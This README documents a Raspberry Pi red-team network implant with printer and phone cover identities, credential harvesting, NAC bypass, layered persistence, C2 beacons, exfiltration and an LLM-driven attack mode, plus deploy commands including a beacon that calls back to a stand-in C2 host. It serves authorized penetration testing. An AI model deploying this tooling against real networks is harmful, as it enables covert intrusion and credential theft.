<p align="center">
  <img src="static/trashpanda_logo.png" alt="TrashPandaPaws Logo">
</p>

<h1 align="center">TrashPandaPaws</h1>

<p align="center">
  <a href="https://github.com/BenjiTrapp/TrashPandaPaws"><img src="https://img.shields.io/badge/GitHub-TrashPandaPaws-181717?logo=github" alt="GitHub"></a>
  <a href="https://benjitrapp.github.io/trashpandapaws-network-implant/"><img src="https://img.shields.io/badge/write--up-the%20why%20behind%20it-ff8c00?logo=jekyll&logoColor=white" alt="Write-up"></a>
  <img src="https://img.shields.io/badge/platform-Raspberry%20Pi%204%20%7C%20CM4-c51a4a?logo=raspberrypi&logoColor=white" alt="Platform">
  <img src="https://img.shields.io/badge/OS-ParrotOS%20ARM64-00e5ff?logo=linux&logoColor=white" alt="OS">
  <a href="docs/C2_DEMO.md"><img src="https://img.shields.io/badge/C2%20Demo-44%20stills%20%2B%204%20GIFs-blueviolet" alt="C2 Demo"></a>
  <img src="https://img.shields.io/badge/transport-HTTPS%20%7C%20DNS%20%7C%20SMB%20%7C%20QUIC%20%7C%20gsocket-blue" alt="Transports">
  <img src="https://img.shields.io/badge/dependencies-stdlib%20only-brightgreen" alt="No Dependencies">
  <img src="https://img.shields.io/badge/license-use%20responsibly-red" alt="License">
</p>

Red Team network hardware implant built on a Raspberry Pi 4 with a custom PCB HAT,
running **ParrotOS** (ARM64). Designed for authorized penetration testing engagements.

<p align="center">
  <img src="docs/screenshots/c2_tour.gif" alt="Raccoon C2 operator GUI, every feature in turn" width="820">
</p>

<p align="center">
  <sub>Every feature of the team server, captured from a running C2 with a real beacon
  checked in &mdash; see <a href="docs/C2_DEMO.md">the demo tour</a> for the detail.</sub>
</p>

## Overview

The Raccoon Implant is an inline Ethernet tap that bridges two network ports on a custom HAT
and captures traffic transparently while providing remote C2 access. The entire device is
powered via PoE from the upstream switch port. It presents itself as either a Cisco IP Phone
or an HP network printer to blend into enterprise infrastructure.

### Highlights

| Area | Capability |
|------|------------|
| **Hardware** | Custom PoE HAT (SI3402-B + TPS54302), USB-GbE via RTL8153B, 3 build variants (Lite / v1 HAT / v2 CM4) |
| **Cover Identity** | Cisco IP Phone 7960 (SIP, RTP, HTTP) or HP LaserJet MFP M478 (PJL, LPD, IPP, SNMP, Telnet) |
| **C2 Transport** | 5 channels — HTTPS, SMB named pipes, QUIC-style UDP and gsocket (a `gs-netcat` forward over the Global Socket Relay Network, **hardware implant only**: a generated build spawns no child, so the generator refuses that leg), plus DNS as a tasking-only side channel, with automatic fallback. Each non-HTTPS channel has a listener or a carrier that terminates it; see [`docs/LISTENERS.md`](docs/LISTENERS.md). gsocket reaches the team server through a third-party relay, which is a rules-of-engagement question before it is a setting — [what it costs](docs/LISTENERS.md#the-fifth-transport-gsocket-over-the-gsrn) |
| **Encryption** | AES-256-GCM on all channels, keys auto-generated or operator-defined |
| **Beacon** | Pure Python stdlib, zero external dependencies, multi-layer obfuscation (1–6 layers zlib+base64) |
| **Operator GUI** | Flask-based team server with embedded SPA: terminal, file browser, pivot map (a visualisation of scan results, not a pivot), profile editor, 16 Impacket tools |
| **Malleable C2** | 8 built-in traffic profiles (Slack, Google, Azure CDN, O365, …), Burp Suite import, real-time profile push |
| **Reverse SOCKS tunnel** | The actual pivot: the implant dials out, the team server opens one authenticated loopback SOCKS5 port per build, and `proxychains`, `nmap` or a browser runs from inside the target network. Not the *pivot map*, which is a visualisation of scan results and carries no traffic. See [`docs/TUNNEL.md`](docs/TUNNEL.md) |
| **Shell session** | An interactive root shell on the implant host, served over the same dialled-out tunnel — the endpoint opens no port for it. One authenticated loopback port per build on the team server; attach with `tools/raccoon_shell.py`. Optional per-session transcripts, off by default. See [`docs/TUNNEL.md`](docs/TUNNEL.md#the-shell-session-and-what-it-leaves-on-the-host) |
| **NAC Bypass** | 802.1X EAPOL forwarding with passive discovery and L2/L3 rewriting |
| **Egress Proxy** | Auto-discovery (env, registry, PAC/WPAD) plus pure-stdlib NTLMv2 proxy authentication via loopback relay |
| **Persistence** | 5 independent autorun layers (systemd, crontab, rc.local, udev, watchdog timer) with PID lock dedup |
| **SMBLoot** | Pure-Python SMB2 browser for remote share enumeration, file read, and download — no impacket on target |
| **Automated Attack** | Optional LLM agent mode inside the operator GUI: eight-phase campaigns, a gate where eight irreversible actions are refused outright and eleven are asked about every time, fail-closed scope, a provider chain so one dead key does not end a run, a strip of seven views — the live stream, the goals you set and cite rows for, the whole campaign as a canvas you pan and zoom, its path, its findings with your triage, what the model cost, and the service itself — six of them reading any campaign in the store back however long ago it ended, an eye that chooses the view, the arrangement of the windows and the campaign in one place, and a Markdown report with every finding's proof basis and every refusal |
| **Two listening sockets** | The agent endpoint (`--port`, `8443`) and the operator interface (`--operator-port`, `8444`, loopback only) are separate sockets, and the server decides by the socket a request arrived on, not by its path — so a request arriving on the agent side **cannot** reach the interface or the `/api/*` routes. A valid operator token does not help it, and neither does anything else: it gets the same cover reply as an unrecognised request. The token is never served in the page either; the GUI asks for it once. See [`docs/REDIRECTOR.md`](docs/REDIRECTOR.md) for putting a redirector in front of it |
| **What is still open** | A hardening pass closed most of what an audit of the C2 found. What it did not close is written down, grouped by consequence, in *Known limits* in [`docs/AGENT.md`](docs/AGENT.md#known-limits) — and for the four of those the code can answer for, a test fails if one is fixed and its entry left in the list |

## Architecture

```mermaid
graph LR
    SW["Switch Port<br/>(PoE 802.3af)"] -->|"RJ45 + PoE"| ETH0["Pi ETH0<br/>(upstream)"]
    ETH0 -->|"PoE Header J14"| POE["HAT PoE<br/>SI3402-B → TPS54302"]
    POE -->|"5V @ 3A"| PI["Raspberry Pi 4<br/>ParrotOS ARM64"]
    ETH0 <-->|"br0 bridge"| ETH1["HAT ETH1<br/>RTL8153B USB GbE"]
    ETH1 -->|"RJ45"| TGT["Target Device"]

    subgraph Raccoon HAT PCB
        POE
        ETH1
    end

    style SW fill:#4a9,stroke:#333,color:#fff
    style TGT fill:#e74,stroke:#333,color:#fff
    style PI fill:#47a,stroke:#333,color:#fff
```

```mermaid
graph TB
    subgraph Software Stack
        MAIN["main.py<br/>Orchestrator"] --> NAC["nac_bypass.py<br/>802.1X Bypass"]
        MAIN --> BRIDGE["bridge_tap.py<br/>L2 Bridge + Sniffer"]
        MAIN --> COVER["Cover Identity"]
        MAIN --> C2["C2 Channel"]
        MAIN --> EXFIL["Exfiltrator"]
        COVER --> CISCO["cisco_phone.py<br/>Cisco IP Phone 7960"]
        COVER --> HP["hp_printer.py<br/>HP LaserJet MFP M478"]
        C2 --> SLIVER["sliver.py<br/>Sliver Beacon (primary)"]
        C2 --> PYBCN["beacon.py<br/>Python Beacon (fallback)"]
        BRIDGE --> PCAP["pcap_writer.py<br/>Rotating PCAP"]
    end

    subgraph Persistence
        SYSD["systemd<br/>raccoon-implant.service"] --> MAIN
        BEACON_SVC["systemd<br/>raccoon-beacon.service"] --> C2_STANDALONE["beacon_standalone.py<br/>Sliver → Fallback"]
        CRON["crontab @reboot"] --> C2_STANDALONE
        RCLOCAL["rc.local"] --> C2_STANDALONE
    end

    style MAIN fill:#47a,stroke:#333,color:#fff
    style SLIVER fill:#c44,stroke:#333,color:#fff
    style C2_STANDALONE fill:#c44,stroke:#333,color:#fff
```

## Hardware

Three build variants are available. Pick the one that fits your engagement:

| | Lite (off-the-shelf) | v1 (Pi 4 + HAT) | v2 (CM4 carrier) |
|---|---|---|---|
| Custom PCB | None | 1 (2-layer HAT) | 1 (4-layer carrier) |
| Boards | Pi + switch | 2 (stacked) | 1 |
| Total size | Pi + switch box | 85×56 + 65×56mm | 85×56mm |
| Cost | ~€95 | ~$75 + PCB | ~$53 + PCB |
| PoE | External (UniFi switch) | Custom HAT | On-board |
| Soldering | None | SMD (HAT) | Fine-pitch (CM4) |
| Best for | Lab / quick deploy / training | Field deployment | Covert long-term |

### Lite: Raspberry Pi + UniFi PoE Switch

Zero soldering, fully off-the-shelf. A Raspberry Pi 4 with a USB Ethernet
adapter and an external UniFi PoE switch for power and connectivity.
Ideal for lab testing, training, and quick field deployments where
stealth is less critical.

```mermaid
graph LR
    UPLINK["Uplink Port<br/>(Target Network)"] -->|"RJ45"| UNIFI["UniFi USW-Flex-Mini<br/>PoE-powered switch"]
    UNIFI -->|"RJ45 → eth0"| PI["Raspberry Pi 4<br/>ParrotOS ARM64"]
    UNIFI -->|"PoE passthrough<br/>(or USB-C PSU)"| PI
    PI -->|"USB 3.0"| USB_ETH["USB GbE Adapter<br/>RTL8153 → eth1"]
    USB_ETH -->|"RJ45"| TGT["Target Device"]

    style UPLINK fill:#4a9,stroke:#333,color:#fff
    style TGT fill:#e74,stroke:#333,color:#fff
    style PI fill:#47a,stroke:#333,color:#fff
    style UNIFI fill:#888,stroke:#333,color:#fff
```

**Shopping List:**

| Qty | Item | Search Term | Est. Price |
|-----|------|-------------|------------|
| 1 | Raspberry Pi 4 Model B 4GB | `Raspberry Pi 4 Model B 4GB RAM` | ~60 € |
| 1 | USB 3.0 Gigabit Ethernet Adapter | `USB 3.0 Gigabit Ethernet Adapter RTL8153` | ~12 € |
| 1 | microSD Card 32GB+ (A2) | `SanDisk Extreme 32GB microSD A2` | ~10 € |
| 1 | UniFi USW-Flex-Mini | `Ubiquiti USW-Flex-Mini` | ~30 € |
| 3 | Short Ethernet cables (30cm) | `Cat6 Ethernet Cable 30cm short` | ~8 € |
| 1 | USB-C PSU 5V 3A (if no PoE) | `Raspberry Pi 4 USB-C Power Supply 5V 3A` | ~10 € |

> **Total: ~€95** without PoE injector. All parts are available from Amazon or similar retailers.

**Power Options:**

| Setup | How |
|-------|-----|
| PoE-powered switch | Connect the UniFi USW-Flex-Mini to a PoE switch port so it powers itself |
| PoE to Pi | Use the USW-Flex-Mini with a PoE splitter (e.g. `UCTRONICS PoE Splitter USB-C 5V`) to feed USB-C into the Pi |
| Standalone | Use a USB-C power supply for the Pi and a regular switch uplink |

**Advantages:**

| ✔ | Detail |
|---|--------|
| No soldering | No custom PCB required. Ready to deploy in 10 minutes. |
| Modular | Components are easy to replace individually. |
| Covert enough | The UniFi switch blends in as a normal network device. |
| Training ready | Well suited for red team training and proof-of-concept demos. |

**Disadvantages:**

| ✘ | Detail |
|---|--------|
| Larger footprint | Two separate devices instead of one integrated board. |
| No integrated PoE | A splitter or USB-C PSU is needed for the Pi. |
| Less covert | Not as concealable as a custom board hidden inside a phone or printer enclosure. |

**Quick Start (Lite):**

```bash
# 1. Flash ParrotOS onto the SD card
# 2. Boot the Pi and connect the USB Ethernet adapter
sudo ./software/setup/bootstrap.sh
sudo ./software/setup/configure_bridge.sh
# Before installing: set c2.encryption_key in /opt/raccoon/configs/raccoon.yaml
# (sudo) to the key your team server runs with (--key). Make one with:
#   python3 -c "import os,base64; print(base64.b64encode(os.urandom(32)).decode())"
sudo ./services/install.sh        # warns if the key is missing or invalid

# 3. Connect UniFi switch uplink to target network, Pi to port 2, target device to port 3
sudo reboot
```

### v1: Raspberry Pi 4 + Custom PoE HAT

| Component               | Part                  | Purpose                        |
|--------------------------|-----------------------|--------------------------------|
| SBC                      | Raspberry Pi 4B 4GB   | Compute (ParrotOS ARM64)      |
| PoE PD Controller        | SI3402-B              | IEEE 802.3af PoE extraction   |
| DC-DC Converter          | TPS54302              | 48V → 5V @ 3A                 |
| USB-to-GbE Controller    | RTL8153B-VB-CG        | Second Ethernet port          |
| RJ45 Jack                | HR911105A             | Downstream Ethernet connector |
| GPIO Header              | 2x20 pin 2.54mm      | Pi HAT interface              |

The table above is the abandoned `raccoon-hat` design. `hardware/bom.csv` and
`hardware/netlist.yaml` are **not** its BOM: they describe the replacement,
`raccoon-tap` (below). PCB files: [`hardware/kicad/`](hardware/kicad/) holds both
(`raccoon-hat.*` abandoned, `raccoon-tap.*` current), KiCad 10.

> [!WARNING]
> **The v1 HAT hardware is at concept stage and is not manufacturable as-is.**
> A design audit on 2026-09-24 found that the schematic carries no usable
> connectivity, the board is unrouted, and the PoE front end is built around a
> part that cannot supply enough power for a Pi 4 with a USB peripheral. One
> documented connection would destroy the TPS54302 on power-up. Do not send
> these files to a fab house. The full findings, corrections applied so far and
> the open decisions are in
> [`hardware/OPEN_QUESTIONS.md`](hardware/OPEN_QUESTIONS.md).
>
> The **Lite** variant above uses only off-the-shelf parts and is the working
> build today.

<details>
<summary><strong>PCB Layout</strong> (click to expand; shows the Raccoon Tap board, not the HAT)</summary>
<br>
<p align="center">
  <img src="static/pcb_boardKiCad.png" alt="Raccoon Tap rev 2.1-draft PCB layout in KiCad: 58x36 mm 4-layer board, routed, front copper and silkscreen over the back GND pour; USB 3.0 plug left, RTL8153B centre, RJ45 MagJack right" width="800">
</p>
<p align="center"><em>Raccoon Tap (rev 2.1-draft), routed layout: front copper (red), back copper with its GND pour (blue), silkscreen. USB 3.0 plug J3 on the left, RTL8153B U3 in the centre, RJ45 MagJack J2 on the right.</em></p>
<p align="center">
  <img src="static/pcb_board_KiCad.png" alt="Raccoon Tap rev 2.1-draft PCB 3D render from KiCad, top side; the USB plug and the RJ45 jack have no 3D models and show as their pads only" width="800">
</p>
<p align="center"><em>Raccoon Tap (rev 2.1-draft), KiCad 3D render of the top side. J2 (RJ45 MagJack) and J3 (USB 3.0 plug) have no 3D models in the library and appear as their footprints only.</em></p>

**What the pictures show: `raccoon-tap`, not the HAT.** A 58 × 36 mm, 4-layer USB 3.0
to Gigabit Ethernet adapter for the Raspberry Pi 4's USB port: RTL8153B-VB-CG,
AP2112K and SY8089 regulators, ESD protection, RJ45 MagJack, USB-A 3.0 plug. It takes
its power from the USB port; it has **no PoE stage and no GPIO header** (PoE is
left to the official Raspberry Pi PoE+ HAT). It is routed, passes KiCad's DRC and ERC
and has a PCBWay fabrication package in [`hardware/fab/`](hardware/fab/) (start
with `hardware/fab/ORDERING.md`). **Nothing has been ordered, built or measured.**
Status and the list of things to measure on a first build:
[`hardware/OPEN_QUESTIONS.md`](hardware/OPEN_QUESTIONS.md).

The abandoned `raccoon-hat` was a 65 × 56 mm 2-layer board with SI3402-B PoE PD,
TPS54302 DC-DC, W25Q16 SPI flash and a 2×20 GPIO header. Its files are kept as the
record only.
</details>

### v2: Integrated Carrier Board (CM4)

Single-board design that replaces the Pi 4 + HAT stack with a Raspberry Pi
Compute Module 4 carrier board. Everything on one 85×56mm 4-layer PCB.

```mermaid
graph LR
    SW["Switch Port<br/>(PoE 802.3af)"] -->|"RJ45 + PoE"| J1["J1 RJ45<br/>(upstream)"]
    J1 -->|"MDI 0-3"| CM4["CM4 Module<br/>BCM2711 quad A72<br/>ParrotOS / Kali"]
    J1 -->|"CT taps"| POE["SI3402-B → TPS54302<br/>PoE → 5V"]
    POE --> CM4
    CM4 -->|"USB 3.0"| RTL["RTL8153B<br/>USB-to-GbE"]
    RTL --> J2["J2 RJ45<br/>(downstream)"]
    J2 --> TGT["Target Device"]
    CM4 --> USBC["USB-C<br/>Debug/Flash"]

    subgraph "Raccoon v2 PCB (85×56mm, 4-layer)"
        J1; POE; CM4; RTL; J2; USBC
    end

    style SW fill:#4a9,stroke:#333,color:#fff
    style TGT fill:#e74,stroke:#333,color:#fff
    style CM4 fill:#47a,stroke:#333,color:#fff
```

| | v1 (Pi 4 + HAT) | v2 (CM4 carrier) |
|---|---|---|
| Boards | 2 (stacked) | 1 |
| Size | 85×56 + 65×56mm | 85×56mm |
| Height | ~25mm | ~10mm |
| Cost | ~$75 | ~$53 |
| ETH1 | USB cable/dongle | On-board traces |
| PCB layers | 2 | 4 |

Design guide: [`hardware/v2-integrated/design-guide.md`](hardware/v2-integrated/design-guide.md)
BOM: [`hardware/v2-integrated/bom.csv`](hardware/v2-integrated/bom.csv)

### Shopping List for v1 HAT Components (Retail)

Additional retail parts needed alongside the v1 HAT PCB:

| Qty | Item | Search Term | Est. Price |
|-----|------|-------------|------------|
| 1 | Raspberry Pi 4 Model B 4GB | `Raspberry Pi 4 Model B 4GB RAM` | ~60 € |
| 1 | microSD Card 32GB+ (A2, U3) | `SanDisk Extreme 32GB microSD A2` | ~10 € |
| 2 | Short Ethernet cables (30cm, Cat6) | `Cat6 Ethernet Cable 30cm short` | ~5 € |

> **Note:** The v1 HAT provides PoE power and the second Ethernet port
> on-board, so no USB adapter or USB-C PSU is needed in production. For lab
> testing without the HAT, use the **Lite** variant above.

### Parts Sourcing (Electronic Distributors)

All ICs and passives for the custom PoE HAT PCB. Links point to manufacturer
part pages on Mouser, DigiKey and LCSC. These are stable part-number URLs.

#### ICs & Active Components

| Part | MPN | Description | Distributor Links |
|------|-----|-------------|-------------------|
| PoE PD Controller | SI3402-B-FS | IEEE 802.3af PD, QFN-20 | [Mouser](https://www.mouser.com/c/?q=SI3402-B-FS) · [DigiKey](https://www.digikey.com/en/products/filter?keywords=SI3402-B-FS) |
| DC-DC Converter | TPS54302DDCR | 3A 28V step-down, SOT-23-6 | [Mouser](https://www.mouser.com/c/?q=TPS54302DDCR) · [DigiKey](https://www.digikey.com/en/products/filter?keywords=TPS54302DDCR) |
| USB-GbE Controller | RTL8153B-VB-CG | USB 3.0 to GbE, QFN-48 | [LCSC](https://www.lcsc.com/search?q=RTL8153B-VB-CG) |
| 3.3V LDO | AP2112K-3.3TRG1 | 600mA LDO, SOT-23-5 | [Mouser](https://www.mouser.com/c/?q=AP2112K-3.3TRG1) · [DigiKey](https://www.digikey.com/en/products/filter?keywords=AP2112K-3.3TRG1) |
| SPI Flash | W25Q16JVSSIQ | 16Mbit, SOP-8 (RTL8153B FW) | [LCSC](https://www.lcsc.com/search?q=W25Q16JVSSIQ) |

#### Magnetics, Connectors & Diodes

| Part | MPN | Description | Distributor Links |
|------|-----|-------------|-------------------|
| PoE Transformer | 750342460 | Flyback 48V:5V | [Mouser](https://www.mouser.com/c/?q=750342460) |
| RJ45 + Magnetics | HR911105A | ⚠ **10/100 only — not gigabit**, see [`OPEN_QUESTIONS.md`](hardware/OPEN_QUESTIONS.md) item 4 | [LCSC](https://www.lcsc.com/search?q=HR911105A) |
| GPIO Header | SSW-120-02-G-D | 2x20 2.54mm, THT | [Mouser](https://www.mouser.com/c/?q=SSW-120-02-G-D) · [DigiKey](https://www.digikey.com/en/products/filter?keywords=SSW-120-02-G-D) |
| USB-A Male | USB 3.0 Type-A Male | SMD, to Pi USB port | [Mouser](https://www.mouser.com/c/?q=USB+3.0+type+A+male+SMD) |
| Schottky Diode | MBRS340T3G | 40V 3A, SMA | [Mouser](https://www.mouser.com/c/?q=MBRS340T3G) |
| TVS Diode | SMBJ58A | 58V PoE protection | [Mouser](https://www.mouser.com/c/?q=SMBJ58A) |
| Dual Schottky | BAT54S | SOT-23 (×2) | [Mouser](https://www.mouser.com/c/?q=BAT54S) |
| Crystal 25MHz | 25MHz 3215 | For RTL8153B | [LCSC](https://www.lcsc.com/search?q=25MHz+3215+crystal) |
| PTC Fuse | nSMD050-24V | 500mA resettable, 1206 | [Mouser](https://www.mouser.com/c/?q=nSMD050-24V) |

#### Passives (Capacitors, Resistors, Inductors, LEDs)

| Part | MPN | Value / Package | Qty | Source |
|------|-----|-----------------|-----|--------|
| Power Inductor | SRN6045TA-100M | 10µH 3A, 1210 | 1 | [Mouser](https://www.mouser.com/c/?q=SRN6045TA-100M) |
| Inductor | LQM21FN4R7M | 4.7µH, 0805 | 1 | [LCSC](https://www.lcsc.com/search?q=LQM21FN4R7M) |
| Electrolytic Cap | UVR1H101MDD1TD | 100µF 50V (×2) | 2 | [Mouser](https://www.mouser.com/c/?q=UVR1H101MDD1TD) |
| MLCC 22µF | CL21A226MQQNNNG | 22µF 10V, 0805 (×2) | 2 | [LCSC](https://www.lcsc.com/search?q=CL21A226MQQNNNG) |
| MLCC 10µF | CL21A106KOQNNNG | 10µF 25V, 0805 (×2) | 2 | [LCSC](https://www.lcsc.com/search?q=CL21A106KOQNNNG) |
| MLCC 100nF | CL05B104KO5NNNC | 100nF, 0402 (×6) | 6 | [LCSC](https://www.lcsc.com/search?q=CL05B104KO5NNNC) |
| MLCC 10pF | CL05C100JB5NNNC | 10pF, 0402 (×2) | 2 | [LCSC](https://www.lcsc.com/search?q=CL05C100JB5NNNC) |
| Resistors | 0402 assorted | 75R, 1K, 10K, 22K, 25.5K, 49.9K, 100K | 10 | [LCSC](https://www.lcsc.com/search?q=RC0402FR) |
| LED Green | 19-217/GHC-YR1S2/3T | 0402 link activity | 1 | [LCSC](https://www.lcsc.com/search?q=19-217%2FGHC-YR1S2) |
| LED Amber | 19-217/Y2C-CQ2R2L/3T | 0402 power | 1 | [LCSC](https://www.lcsc.com/search?q=19-217%2FY2C-CQ2R2L) |

> **Tip:** Order passives (capacitors, resistors, LEDs) from LCSC. They
> ship from Shenzhen with low minimums and stock every Samsung/Yageo/Murata
> part. ICs and the transformer are easier to source from Mouser/DigiKey
> where authenticity is guaranteed.

## Software

### Features

| Category | Feature |
|----------|---------|
| **Network** | Transparent Ethernet bridge acting as a zero-config inline tap |
| **Capture** | Selective traffic capture with BPF filters and rotating PCAP output |
| **Cover: Cisco** | Cisco IP Phone 7960 emulating SIP, RTP, and an HTTP admin interface |
| **Cover: HP** | HP Color LaserJet Pro MFP M478 emulating HTTP (401), JetDirect/PJL (9100), LPD (515), CUPS/IPP (631), SNMP (161), and Telnet (23) |
| **NAC Bypass** | 802.1X bypass via EAPOL forwarding, passive discovery, and ebtables/iptables L2/L3 rewriting |
| **Remote Access** | SSH reverse tunnel (autossh) and VNC (headless x11vnc), independently configurable |
| **Credential Capture** | HTTP Basic Auth and Telnet login attempts |
| **C2 Beacon** | Multi-channel beacon over HTTPS, DNS, SMB, and QUIC with jittered callbacks |
| **Egress recovery** | When a dropped implant cannot reach the team server, an operator-written policy lets it try one connection-establishing verb per stuck cycle on its own — select a proxy, re-run discovery, or bring the gsocket carrier up — inside a gate in code it cannot widen, and off by default. See [`docs/EGRESS_DECIDER.md`](docs/EGRESS_DECIDER.md) |
| **A way out it finds itself** | A second process watches the tapped port for what the *host* proves works — EAPOL, a captive portal the host got past, the proxy and credential it uses, open SSIDs — and the implant's moves are ordered by an expected-value check that grows with time dark instead of by the operator's list. Four rungs in cost order, the loudest one-shot and last, the local model off by default. Rungs 1 to 3 are the way out; rung 4 takes the host's identity and **has not been run on a switch** — see the note at the head of its section. Drop-box only, off by default. See [`docs/WAY_OUT.md`](docs/WAY_OUT.md) |
| **Exfiltration** | Data exfil via DNS tunneling or HTTPS |
| **Reliability** | Watchdog and systemd auto-recovery with 5 independent persistence layers |
| **Logging** | Full Cisco IOS-style logging |

### Cover Modes

| Mode | Config Value | Services | Use Case |
|------|-------------|----------|----------|
| Cisco VoIP Phone | `cisco_phone` | HTTP :80, SIP :5060, RTP :10000 | VoIP-heavy environments |
| HP Network Printer | `hp_printer` | HTTP :80, PJL :9100, LPD :515, IPP :631, SNMP :161, Telnet :23 | Office environments with network printers |

Set `device_mode` at the top of `configs/raccoon.yaml` to switch.

<table>
<tr>
<td width="50%" align="center">
<strong>Cisco IP Phone 7960</strong><br><br>
<img src="static/cover_cisco_phone.png" alt="Cisco IP Phone 7960 Login Page" width="380"><br><br>
Emulates Cisco Unified Communications login portal with SIP, RTP, and credential harvesting.
</td>
<td width="50%" align="center">
<strong>HP Color LaserJet Pro MFP M478</strong><br><br>
<img src="static/cover_hp_printer.png" alt="HP LaserJet MFP M478 EWS Login" width="380"><br><br>
Emulates HP Embedded Web Server with JetDirect, LPD, IPP, SNMP, and Telnet services.
</td>
</tr>
</table>

Both covers include credential harvesting, browser fingerprinting (Canvas, WebGL, WebRTC), and realistic device metadata with proper vendor OUI MAC addresses.

### Quick Setup

#### Option A: Image Builder (recommended)

Build a ready-to-boot SD card from your workstation without any manual setup on the Pi.
Runs on Linux, macOS, or WSL2.

```bash
# Flash SD card directly (interactive, confirms before writing)
sudo ./software/setup/build_image.sh /dev/sdX

# With WiFi for headless first boot
sudo ./software/setup/build_image.sh /dev/sdX --wifi MyNetwork:MyPassword

# With custom config and credentials
sudo ./software/setup/build_image.sh /dev/sdX \
  --config /path/to/raccoon.yaml \
  --user operator:s3cret \
  --wifi FieldOps:hunter2

# Build image only (don't flash)
sudo ./software/setup/build_image.sh --no-flash
# → .build/output/trashpandapaws-6.2.img
```

The image builder downloads ParrotOS ARM64, injects the Raccoon software and config,
and creates a first-boot provisioning service that installs all dependencies, configures
networking, and enables all services automatically. Insert the SD card, power on, wait
~5 minutes for first boot.

#### Option B: Manual setup

On a fresh ParrotOS ARM64 installation (Raspberry Pi 4):

```bash
sudo ./software/setup/bootstrap.sh       # system deps + ParrotOS hardening
sudo ./software/setup/configure_bridge.sh # bridge eth0 <-> eth1
sudo ./services/install.sh               # systemd + beacon persistence
sudo reboot                              # activates MAC spoof + bridge + beacon autorun
```

**Set `c2.encryption_key` first.** The implant has no default key and derives
none: with `c2.fallback.enabled` on and no valid key in
`/opt/raccoon/configs/raccoon.yaml` (edit with `sudo`), it refuses to start, and
`raccoon-beacon` shows only "activating (auto-restart)" because that unit's
output goes to `/opt/raccoon/logs/beacon.log`. Use the same base64 key as the
team server's `--key`; make one with
`python3 -c "import os,base64; print(base64.b64encode(os.urandom(32)).decode())"`.
`install.sh` checks this and warns before it enables anything.

After reboot the C2 beacon starts automatically via 5 independent persistence layers. No manual `systemctl start` is needed.

### Beacon Persistence (Autorun)

```mermaid
graph TD
    BOOT["Pi Boot<br/>(ParrotOS)"] --> MAC["raccoon-macspoof.service<br/>MAC Spoofing"]
    MAC --> NET["Network Online"]

    NET --> SVC["Layer 1: systemd<br/>raccoon-beacon.service<br/>(30s delay)"]
    NET --> CRON["Layer 2: crontab<br/>@reboot<br/>(45s delay)"]
    NET --> RC["Layer 3: rc.local<br/>(60s delay)"]
    NET --> UDEV["Layer 4: udev<br/>on eth0 up<br/>(30s delay)"]

    SVC --> PID{"PID Lock<br/>/run/raccoon-beacon.pid"}
    CRON --> PID
    RC --> PID
    UDEV --> PID

    PID -->|"first wins"| BEACON["beacon_standalone.py<br/>HTTPS + DNS C2"]
    PID -->|"duplicates exit"| SKIP["exit 0"]

    TIMER["Layer 5: systemd timer<br/>every 5 min"] -->|"if beacon dead"| SVC

    style BEACON fill:#c44,stroke:#333,color:#fff
    style PID fill:#fa0,stroke:#333,color:#000
    style TIMER fill:#47a,stroke:#333,color:#fff
```

The PID lock file prevents duplicate instances. Whichever layer starts first holds the lock and the rest exit silently. The systemd timer watchdog restarts the beacon if all instances die.

### Why ParrotOS?

| Reason | Detail |
|--------|--------|
| Pre-installed tools | scapy, tcpdump, nmap, aircrack, john, hashcat, and more |
| Hardened base | Debian base with AppArmor profiles |
| Lighter than Kali | Smaller attack surface with lighter desktop options |
| ARM64 support | Official images for Raspberry Pi 4 |
| MAC spoofing | `macchanger` included for boot-time MAC spoofing |
| Package management | Familiar `apt` ecosystem |

### C2: Sliver Integration

The Raccoon Implant uses [Sliver](https://github.com/BishopFox/sliver) as the primary C2 framework.
The custom Python beacon serves as a fallback if the Sliver binary is unavailable.

```mermaid
graph LR
    subgraph "Operator Machine"
        SERVER["Sliver Server"] -->|"generate beacon<br/>--os linux --arch arm64"| BIN["raccoon implant<br/>(Go binary)"]
    end

    BIN -->|"scp / staging URL"| PI["Raspberry Pi 4<br/>/opt/raccoon/bin/implant"]

    subgraph "Raccoon Implant (Target Network)"
        PI --> MGR["sliver.py<br/>SliverManager"]
        MGR -->|"primary"| SLIVER["Sliver Beacon<br/>mTLS / HTTPS / DNS"]
        MGR -->|"if binary missing"| FALLBACK["beacon.py<br/>Python Fallback<br/>HTTPS / DNS / SMB / QUIC / gsocket"]
    end

    SLIVER -->|"mTLS :8888<br/>HTTPS :443<br/>DNS"| SERVER
    FALLBACK -->|"HTTPS / DNS / SMB / QUIC"| SERVER
    FALLBACK -->|"gsocket:<br/>gs-netcat dials out"| GSRN["Global Socket<br/>Relay Network<br/>(third party)"]
    GSRN -->|"paired by shared secret"| SERVER

    style SLIVER fill:#c44,stroke:#333,color:#fff
    style FALLBACK fill:#fa0,stroke:#333,color:#000
    style GSRN fill:#777,stroke:#333,color:#fff
    style SERVER fill:#47a,stroke:#333,color:#fff
```

**Deployment (on operator machine):**

```bash
# Option 1: Interactive, opens Sliver console
./software/setup/deploy_sliver.sh generate

# Option 2: Automated, generates with defaults
./software/setup/deploy_sliver.sh generate-auto c2.example.com

# Deploy to implant device
./software/setup/deploy_sliver.sh deploy 192.168.1.100

# Or generate + deploy in one step
./software/setup/deploy_sliver.sh full c2.example.com 192.168.1.100
```

**Recommended Sliver generate command:**

```
generate beacon --os linux --arch arm64 \
  --mtls c2.example.com:8888 \
  --http c2.example.com \
  --dns c2.example.com \
  --seconds 300 --jitter 20 \
  --skip-symbols \
  --name raccoon \
  --save ./bin/implant
```

### C2: Team Server (Operator GUI)

The Raccoon C2 Team Server is a Flask-based command & control server with an
embedded single-page operator GUI. It manages beacon agents, provides an
interactive terminal, and integrates offensive tooling for post-exploitation.

```mermaid
graph LR
    subgraph "Operator"
        BROWSER["Browser<br/>GUI on 127.0.0.1:8444"]
    end

    subgraph "Raccoon C2 Team Server"
        FLASK["Flask API<br/>+ Embedded GUI"]
        TOOLS["Server-Side Tools<br/>Impacket · NXC · Lsassy<br/>RelayKing · Responder"]
    end

    subgraph "Target Network"
        B1["Beacon 1<br/>(Raccoon Implant)"]
        B2["Beacon 2<br/>(Pivot Host)"]
    end

    BROWSER -->|"Bearer Token<br/>HTTPS"| FLASK
    FLASK <-->|"AES-256-GCM<br/>encrypted tasking<br/>on :8443"| B1
    FLASK <-->|"AES-256-GCM"| B2
    FLASK --- TOOLS

    style FLASK fill:#c44,stroke:#333,color:#fff
    style TOOLS fill:#47a,stroke:#333,color:#fff
    style B1 fill:#fa0,stroke:#333,color:#000
    style B2 fill:#fa0,stroke:#333,color:#000
```

